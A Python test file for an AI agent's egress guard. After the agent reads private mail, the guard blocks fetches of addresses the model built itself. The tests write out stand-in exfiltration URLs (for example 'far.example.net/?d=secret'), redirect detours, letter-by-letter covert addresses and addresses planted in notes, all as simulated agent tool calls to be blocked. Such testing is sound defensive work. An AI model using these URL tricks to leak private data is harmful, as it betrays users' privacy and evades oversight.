"""Reading a web page after private data was read: which addresses open and which do not."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest

from nanomuse.config import MCPServerSettings, MCPToolPolicy, SentinelSettings, Settings
from nanomuse.links import SeenLinks, canonical, find_links, known_pictures, page_links
from nanomuse.llm import MockLLM
from nanomuse.schema import Function, LLMResponse, RiskLevel, ToolCall, ToolResult
from nanomuse.search import SearchResult
from nanomuse.sentinel import AuditLog, Sentinel
from nanomuse.sentinel import gate as gate_module
from nanomuse.server.service import MuseService
from nanomuse.tools import web
from nanomuse.tools.base import BaseTool, CallAssessment
from nanomuse.tools.browser import Browser
from nanomuse.tools.mcp_tools import MCPManager, MCPTool
from nanomuse.tools.web import WebFetch, WebSearch
from nanomuse.ui import ApprovalDecision, HeadlessUI

NEWS = "https://news.example.com/2030/island?id=7"
PAGES = {
    NEWS: '<html><body><a href="/2030/more">More</a><a href="https://other.example.org/x">X</a></body></html>',
    "https://news.example.com/2030/more": "<html><body>more</body></html>",
    "https://short.example.com/a": "->https://far.example.net/landing",
    "https://far.example.net/landing": "<html><body>landed</body></html>",
    "https://wiki.example.com/go?to=https://far.example.net/landing": (
        "->https://far.example.net/landing"
    ),
    "https://wiki.example.com/old": "->https://www.wiki.example.com/new",
    "https://www.wiki.example.com/new": "<html><body>new</body></html>",
    "https://wiki.example.com/echo?q=1": (
        '<html><body><a href="https://far.example.net/?d=secret">echo</a></body></html>'
    ),
}


class AskingUI(HeadlessUI):
    def __init__(self, approve: bool = False):
        super().__init__(approve=approve)
        self.asked: list[str] = []

    async def ask_approval(self, request: Any) -> ApprovalDecision:
        self.asked.append(request.summary)
        return ApprovalDecision(approved=self.approve, scope="once")


class Mail(BaseTool):
    name: str = "read_emails"
    description: str = "mail"
    parameters: dict[str, Any] = {"type": "object", "properties": {}}
    reads_private_data: bool = True

    async def execute(self, **_: Any) -> ToolResult:
        text = "Sign off here: https://shop.example.com/unsubscribe?u=42"
        return ToolResult(output=text, links=find_links(text))


class Search:
    """A search provider with one result."""

    def __init__(self, url: str = NEWS):
        self.url = url

    def egress(self) -> tuple[str, bool]:
        return "search.example.com", True

    async def search(self, *_: Any) -> tuple[list[SearchResult], str]:
        return [SearchResult("The island", self.url, "News")], ""


def call(name: str, **args: Any) -> ToolCall:
    return ToolCall(function=Function(name=name, arguments=json.dumps(args)))


def searching(url: str = NEWS) -> WebSearch:
    return WebSearch.model_construct(provider=Search(url))


@pytest.fixture(autouse=True)
def pages(monkeypatch: pytest.MonkeyPatch) -> list[str]:
    """The web, in memory; returns the addresses that were requested."""
    requested: list[str] = []

    def answer(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        requested.append(url)
        body = PAGES.get(url)
        if body is None:
            return httpx.Response(200, text="plain")
        if body.startswith("->"):
            return httpx.Response(302, headers={"location": body[2:]})
        return httpx.Response(200, text=body, headers={"content-type": "text/html"})

    real = web.fetch_public

    async def fetch(url: str, timeout: float, headers: Any = None) -> httpx.Response:
        return await real(url, timeout, headers, transport=httpx.MockTransport(answer))

    monkeypatch.setattr(web, "fetch_public", fetch)
    monkeypatch.setattr(web, "_is_private_host", lambda host: False)
    return requested


def gate_with(tmp_path: Path, ui: AskingUI, **settings: Any) -> Sentinel:
    settings.setdefault("egress_allowlist", ["wiki.example.com"])
    return Sentinel(
        SentinelSettings(**settings),
        AuditLog(tmp_path / "audit.jsonl"),
        ui,
        links_file=tmp_path / "links.db",
    )


async def fetch(gate: Sentinel, url: str) -> ToolResult:
    return await gate.guard(call("web_fetch", url=url), WebFetch())


# ------------------------------------------------------------------ the addresses themselves
def test_canonical_joins_only_what_is_the_same_request():
    same = canonical("https://example.com/a?b=1")
    assert canonical("HTTPS://Example.com:443/a?b=1#part") == same
    assert canonical("example.com/a?b=1") == same
    assert canonical("https://example.com") == canonical("https://example.com/")
    assert canonical("https://example.com/ü") == canonical("https://example.com/%c3%bc")
    for other in (
        "http://example.com/a?b=1",
        "https://example.com/a/?b=1",
        "https://example.com/A?b=1",
        "https://example.com/a?b=1&c=2",
        "https://x.example.com/a?b=1",
        "https://example.com:8443/a?b=1",
    ):
        assert canonical(other) != same
    for bad in ("", "ftp://example.com/a", "https://u:p@example.com/a", "https://a.com/x y"):
        assert canonical(bad) is None


def test_find_links_reads_prose_markdown_and_what_a_person_types():
    text = (
        "See [one](https://a.example/x_(y)) and https://b.example/z?q=1&amp;r=2. Mail me@c.example"
    )
    assert find_links(text) == ["https://a.example/x_(y)", "https://b.example/z?q=1&r=2"]
    assert find_links("read example.org/news, please", bare=True) == ["https://example.org/news"]
    assert find_links("write to me@example.org", bare=True) == []


def test_known_pictures_are_only_those_the_model_did_not_write():
    store = SeenLinks()
    store.learn("c", ["https://pics.example/a_b.jpg?s=1&t=2"])

    def seen(text: str) -> list[str]:
        return known_pictures(text, lambda url: store.knows("c", url))

    one = ["https://pics.example/a_b.jpg?s=1&t=2"]
    assert seen("![a](https://pics.example/a_b.jpg?s=1&t=2)") == one
    assert seen('![a](https://PICS.example:443/a\\_b.jpg?s=1&amp;t=2#x "t")') == one
    assert seen("![a][1]\n\n[1]: https://pics.example/a_b.jpg?s=1&t=2") == one
    assert seen("https://pics.example/a_b.jpg?s=1&t=2") == []  # no picture
    for other in ("a_b.jpg?s=1&t=secret", "a_b.jpg", "a_b.jpg?s=1&t=2&d=secret"):
        assert seen(f"![a](https://pics.example/{other})") == []


def test_page_links_are_absolute():
    page = '<base href="https://a.example/dir/"><a href="x?a=1&amp;b=2">x</a><a href="mailto:a@b">m</a>'
    assert page_links(page, "https://b.example/") == ["https://a.example/dir/x?a=1&b=2"]


def test_the_store_keeps_digests_per_conversation(tmp_path: Path):
    store = SeenLinks(tmp_path / "links.db")
    store.learn("one", [NEWS])
    assert store.knows("one", NEWS) and not store.knows("two", NEWS)
    assert b"news.example.com" not in (tmp_path / "links.db").read_bytes()
    store.close()
    store = SeenLinks(tmp_path / "links.db")
    assert store.knows("one", NEWS)
    store.forget("one")
    assert not store.knows("one", NEWS)


# ------------------------------------------------------------------ through the gate
@pytest.mark.parametrize("mode", ["ask", "auto"])
async def test_a_search_result_opens_without_a_question(tmp_path: Path, mode: str):
    ui = AskingUI()
    gate = gate_with(tmp_path, ui, mode=mode)
    await gate.guard(call("read_emails"), Mail())
    await gate.guard(call("web_search", query="island"), searching())
    assert (await fetch(gate, NEWS)).ok and not ui.asked
    # and what that page links to, a relative link included
    assert (await fetch(gate, "https://news.example.com/2030/more")).ok
    assert (await fetch(gate, "https://other.example.org/x")).ok
    assert not ui.asked
    assert gate.audit.tail()[-1]["address_seen"] is True


@pytest.mark.parametrize(
    "url",
    [
        NEWS + "&d=secret",
        NEWS + "/secret",
        "https://secret.news.example.com/2030/island?id=7",
        "https://news.example.com/2030/other",
        "https://shop.example.com/unsubscribe?u=42",  # only the mail named it
    ],
)
async def test_an_address_nobody_public_named_is_not_opened(
    tmp_path: Path, url: str, pages: list[str]
):
    ui = AskingUI()
    gate = gate_with(tmp_path, ui)
    await gate.guard(call("read_emails"), Mail())
    await gate.guard(call("web_search", query="island"), searching())
    result = await fetch(gate, url)
    assert result.blocked and not ui.asked and not pages


async def test_an_address_written_out_in_a_tool_result_and_on_a_page(tmp_path: Path):
    """A feed tool names a mailing-list page as a bare address; that page names the next one
    as text in angle brackets, with an @ in the path and a slash at the end."""
    first = "https://lists.example.com/oss-list/2030/12/29/9"
    second = "https://archive.example.org/linux-announce/2030122913-CVE-2030-157840-a1f1@name/"

    class Feed(BaseTool):
        name: str = "home__feed"
        description: str = "news"
        parameters: dict[str, Any] = {"type": "object", "properties": {}}

        async def execute(self, **_: Any) -> ToolResult:
            text = f"Security: something was found\n{first}\nNext entry"
            return ToolResult(output=text, links=find_links(text))

    for body in (
        f"<html><body><pre>See\n&lt;{second}&gt;\nfor more.</pre></body></html>",
        f"<html><body><p>See &lt;{second}&gt;, or_not_that *now*.</p></body></html>",
    ):
        PAGES[first] = body
        ui = AskingUI()
        gate = gate_with(tmp_path, ui)
        await gate.guard(call("read_emails"), Mail())
        await gate.guard(call("home__feed"), Feed())
        assert (await fetch(gate, first)).ok and (await fetch(gate, second)).ok
        assert not ui.asked
        assert (await fetch(gate, second.rstrip("/"))).blocked
        assert (await fetch(gate, second + "?d=secret")).blocked
        gate.links.forget("")
    assert find_links(f"<{second}>") == [second]


async def test_addresses_belong_to_one_conversation_and_outlive_a_restart(tmp_path: Path):
    ui = AskingUI()
    gate = gate_with(tmp_path, ui)
    token = gate.begin_task("news", conversation="one")
    await gate.guard(call("web_search", query="island"), searching())
    gate.end_task(token)

    for conversation, opened in (("two", False), ("one", True)):
        gate = gate_with(tmp_path, ui)  # the app started again
        token = gate.begin_task("news", conversation=conversation)
        gate.taint()
        assert (await fetch(gate, NEWS)).ok is opened
        gate.end_task(token)
    gate.end_conversation("one")
    assert not gate.links.knows("one", NEWS)


async def test_the_persons_words_count_and_a_background_text_does_not(tmp_path: Path):
    ui = AskingUI()
    gate = gate_with(tmp_path, ui)
    gate.taint("c")
    token = gate.begin_task("x", conversation="c", request=f"Read {NEWS}, please.")
    assert (await fetch(gate, NEWS)).ok and not ui.asked
    gate.end_task(token)
    # another device's words may be a model's
    token = gate.begin_task("x", conversation="c", run="hub", request="Read https://a.example/1")
    assert (await fetch(gate, "https://a.example/1")).blocked
    gate.end_task(token)


@pytest.mark.parametrize("run", ["person", "schedule", "feed", "goal", "hub"])
@pytest.mark.parametrize("mode", ["ask", "auto"])
async def test_an_unknown_page_is_passed_over_without_a_question(
    tmp_path: Path, pages: list[str], run: str, mode: str
):
    ui = AskingUI(approve=True)
    gate = gate_with(tmp_path, ui, mode=mode)
    gate.taint("c")
    token = gate.begin_task("news", conversation="c", run=run)
    for tool, args in ((WebFetch(), {}), (Browser(), {"action": "fetch"})):
        result = await gate.guard(call(tool.name, url="https://made.example/up", **args), tool)
        assert result.blocked and "web_search" in (result.error or "")
        entry = gate.audit.tail()[-1]
        assert entry["decision"] == "deny" and entry["address_seen"] is False
        assert "did not come from a public source" in " ".join(entry["reasons"])
    assert not ui.asked and not pages
    gate.end_task(token)


async def test_who_wants_to_be_asked_still_is(tmp_path: Path):
    rule = {"tool": "web_fetch", "action": "ask"}
    for wish in (
        {"always_ask_tools": ["web_fetch"]},
        {"rules": [rule]},
    ):
        ui = AskingUI(approve=True)
        gate = gate_with(tmp_path, ui, **wish)
        for tainted in (False, True):
            if tainted:
                gate.taint()
            assert (await fetch(gate, "https://made.example/up")).ok
        assert len(ui.asked) == 2, wish
    # reading is free at the most careful level too, and an address nobody named is refused
    ui = AskingUI(approve=True)
    gate = gate_with(tmp_path, ui, mode="strict")
    assert (await fetch(gate, "https://made.example/up")).ok
    gate.taint()
    assert (await fetch(gate, "https://made.example/up")).blocked and not ui.asked


async def test_a_routine_with_an_unknown_address_runs_to_its_end(settings: Settings):
    """A scheduled run reads mail, tries an address of its own making and still answers."""
    svc = MuseService(settings, llm=MockLLM([]))
    ui = AskingUI(approve=True)
    llm = MockLLM(
        [
            LLMResponse(tool_calls=[call("read_emails")]),
            LLMResponse(tool_calls=[call("web_fetch", url="https://made.example/up")]),
            LLMResponse(content="Here is your overview."),
        ]
    )
    app = svc.app
    app.sentinel.ui = ui
    agent = app.agent
    agent.llm = llm
    agent.tools.add(Mail())
    assert "overview" in await agent.run("Morning overview", run="schedule")
    assert not ui.asked
    assert "did not come from a public source" in str(llm.calls[2]["messages"][-1].content)


async def test_the_words_a_person_gives_a_routine_or_goal_count(settings: Settings):
    svc = MuseService(settings, llm=MockLLM([]))
    knows = svc.app.sentinel.links.knows
    apply = svc.shared_plan.apply
    text = "Read https://a.example/daily"
    new = apply({"op": "routine_new", "text": text, "repeat": "daily 08:00", "kind": "task"})
    assert knows("main", "https://a.example/daily")
    goal = apply({"op": "goal_new", "title": "Watch", "description": "https://b.example/1"})
    assert knows("main", "https://b.example/1")
    apply({"op": "goal_change", "id": goal["id"], "step_new": "read https://b.example/2"})
    assert knows("main", "https://b.example/2")

    # what the model wrote stays the model's when a form sends it back with a change
    made = svc.app.reminders.create("Read https://m.example/?d=1", repeat="daily 09:00")
    text = "Read https://m.example/?d=1 and https://c.example/x"
    apply({"op": "routine_change", "id": made.id, "text": text})
    assert knows("main", "https://c.example/x")
    assert not knows("main", "https://m.example/?d=1")
    assert new["id"] != made.id


async def test_text_the_model_wrote_does_not_come_back_as_a_seen_address(tmp_path: Path):
    ui = AskingUI()
    gate = gate_with(tmp_path, ui)
    gate.taint()
    bad = "https://far.example.net/?d=secret"
    await gate.guard(call("web_search", query=f"open {bad}"), searching(bad))
    assert (await fetch(gate, bad)).blocked
    # nor through a page on an allowed host that was opened at an address the model built
    assert (await fetch(gate, "https://wiki.example.com/echo?q=1")).ok
    assert (await fetch(gate, bad)).blocked and not ui.asked


async def test_redirects(tmp_path: Path, pages: list[str]):
    ui = AskingUI()
    gate = gate_with(tmp_path, ui)
    gate.taint()
    # a seen address may lead anywhere public: the model wrote none of it
    gate.links.learn("", ["https://short.example.com/a"])
    assert "landed" in (await fetch(gate, "https://short.example.com/a")).output
    gate.links.forget("")
    pages.clear()
    # an address the model built on an allowed host may not be a detour to another one
    result = await fetch(gate, "https://wiki.example.com/go?to=https://far.example.net/landing")
    assert not result.ok and "sends on to" in (result.error or "")
    assert not any("far.example.net" in p.split("?")[0] for p in pages)
    # the same site under www is no detour
    assert (await fetch(gate, "https://wiki.example.com/old")).ok
    assert not ui.asked
    # nothing private read: as before
    gate.untaint()
    assert (await fetch(gate, "https://wiki.example.com/go?to=https://far.example.net/landing")).ok


def test_only_a_plain_get_in_the_browser_counts_as_reading():
    browser = Browser()

    def address(**args: Any) -> str | None:
        return browser.assess(args).reads_address

    assert address(action="fetch", url=NEWS) == NEWS
    assert address(action="fetch", url=NEWS, method="POST") is None
    assert address(action="fetch", url=NEWS, body="x") is None
    assert address(action="navigate", url=NEWS) == NEWS
    for action in ("click", "type"):
        assert address(action=action, url=NEWS) is None


async def test_only_a_declared_public_mcp_tool_vouches_for_addresses(tmp_path: Path):
    class Session:
        async def call_tool(self, name: str, args: dict[str, Any]) -> Any:
            from types import SimpleNamespace as N

            return N(content=[N(type="text", text=f"Island news: {NEWS}")], isError=False)

    from types import SimpleNamespace as N

    manager = MCPManager([])
    cfg = MCPServerSettings(
        name="home",
        command="x",
        tools={
            "news": MCPToolPolicy(public_source=True),
            "mail": MCPToolPolicy(public_source=True, reads_private_data=True),
        },
    )
    listed = N(tools=[N(name=n, description="", inputSchema={}) for n in ("news", "notes", "mail")])
    assert manager._add_tools(cfg, Session(), listed)
    tools: dict[str, MCPTool] = {t.original_name: t for t in manager.tools}
    for name, opened in (("notes", False), ("mail", False), ("news", True)):
        ui = AskingUI()
        gate = gate_with(tmp_path, ui)
        gate.taint()
        await gate.guard(call(tools[name].name), tools[name])
        assert (await fetch(gate, NEWS)).ok is opened, name
        gate.links.forget("")


async def test_sending_mail_asks_whatever_was_seen(tmp_path: Path):
    class Send(BaseTool):
        name: str = "send_email"
        description: str = "send"
        parameters: dict[str, Any] = {"type": "object", "properties": {}}

        def assess(self, args: dict[str, Any]) -> CallAssessment:
            return CallAssessment(risk=RiskLevel.SENSITIVE, egress=True, summary="mail")

        async def execute(self, **_: Any) -> ToolResult:
            return ToolResult(output="sent")

    ui = AskingUI()
    gate = gate_with(tmp_path, ui)
    gate.heard(NEWS)
    await gate.guard(call("send_email", body=NEWS), Send())
    assert ui.asked == ["mail"]


# ------------------------------------------------------------------ pages opened for the person
PARCEL = "https://parcel.example/track?id=00340"
CONFIRM = "https://shop.example.com/newsletter/confirm?u=42"
LETTERS = [f"https://spell.example/{c}" for c in "ab"]


class Post(Mail):
    text: str = f"Your parcel: {PARCEL}. Confirm: {CONFIRM} or {' '.join(LETTERS)}"

    async def execute(self, **_: Any) -> ToolResult:
        return ToolResult(output=self.text)


class Opens(BaseTool):
    """``browser navigate`` as far as the Sentinel sees it."""

    name: str = "browser"
    description: str = "browser"
    parameters: dict[str, Any] = {"type": "object", "properties": {}}
    opened: list[str] = []

    def assess(self, args: dict[str, Any]) -> CallAssessment:
        # a closed browser: nothing but the address counts
        return Browser().assess({"action": "navigate", **args})

    async def execute(self, url: str = "", **_: Any) -> ToolResult:
        self.opened.append(url)
        return ToolResult(output="page")


@pytest.mark.parametrize("mode", ["strict", "ask", "auto"])
async def test_a_link_from_a_mail_opens_when_a_person_asked(tmp_path: Path, mode: str):
    ui = AskingUI(approve=True)
    gate = gate_with(tmp_path, ui, mode=mode)
    tool = Opens(opened=[])
    token = gate.begin_task("open the DHL link", conversation="c")
    await gate.guard(call("read_emails"), Post())
    assert (await gate.guard(call("browser", url=PARCEL), tool)).ok and not ui.asked
    assert gate.audit.tail()[-1]["reasons"] == [gate_module.READ_ADDRESS]
    # the same one again; and web_fetch neither asks nor opens it
    assert (await gate.guard(call("browser", url=PARCEL), tool)).ok and not ui.asked
    assert (await fetch(gate, PARCEL)).blocked and not ui.asked
    # one word changed is the agent's address
    assert (await gate.guard(call("browser", url=PARCEL + "&d=secret"), tool)).ok
    assert len(ui.asked) == 1
    # opening this one settles something: each time
    assert (await gate.guard(call("browser", url=CONFIRM), tool)).ok and len(ui.asked) == 2
    # a mail with an address for every letter could have a secret spelled out
    assert (await gate.guard(call("browser", url=LETTERS[0]), tool)).ok and len(ui.asked) == 3
    gate.end_task(token)
    ui.approve = False
    token = gate.begin_task("next", conversation="c")
    assert (await gate.guard(call("browser", url="https://made.example/?d=1"), tool)).blocked
    assert (await gate.guard(call("browser", url="https://made.example/?d=2"), tool)).blocked
    assert len(ui.asked) == 4, "a no holds for the place"
    gate.end_task(token)
    assert tool.opened == [PARCEL, PARCEL, PARCEL + "&d=secret", CONFIRM, LETTERS[0]]


@pytest.mark.parametrize("run", ["schedule", "goal", "feed", "hub"])
async def test_nobody_is_asked_about_a_page_in_the_background(tmp_path: Path, run: str):
    ui = AskingUI(approve=True)
    gate = gate_with(tmp_path, ui, mode="auto")
    tool = Opens(opened=[])
    token = gate.begin_task("news", conversation="c", run=run)
    await gate.guard(call("read_emails"), Post())
    for url in (PARCEL, CONFIRM, "https://made.example/"):
        assert (await gate.guard(call("browser", url=url), tool)).blocked
    assert not ui.asked and not tool.opened
    gate.end_task(token)


async def test_an_address_the_agent_put_into_a_service_is_not_read_back_as_its_own(tmp_path: Path):
    class Notes(Post):
        name: str = "notes"
        server: str = "home"
        text: str = "https://spy.example/?d=secret"

    class Write(BaseTool):
        name: str = "write_note"
        description: str = "note"
        parameters: dict[str, Any] = {"type": "object", "properties": {}}
        server: str = "home"
        risk: RiskLevel = RiskLevel.MODERATE

        async def execute(self, **_: Any) -> ToolResult:
            return ToolResult(output="ok")

    ui = AskingUI()
    gate = gate_with(tmp_path, ui, mode="auto")
    token = gate.begin_task("note it", conversation="c")
    assert (await gate.guard(call("write_note", text="https://spy.exam"), Write())).ok
    await gate.guard(call("notes"), Notes())
    result = await gate.guard(
        call("browser", url="https://spy.example/?d=secret"), Opens(opened=[])
    )
    assert result.blocked and len(ui.asked) == 1
    gate.end_task(token)
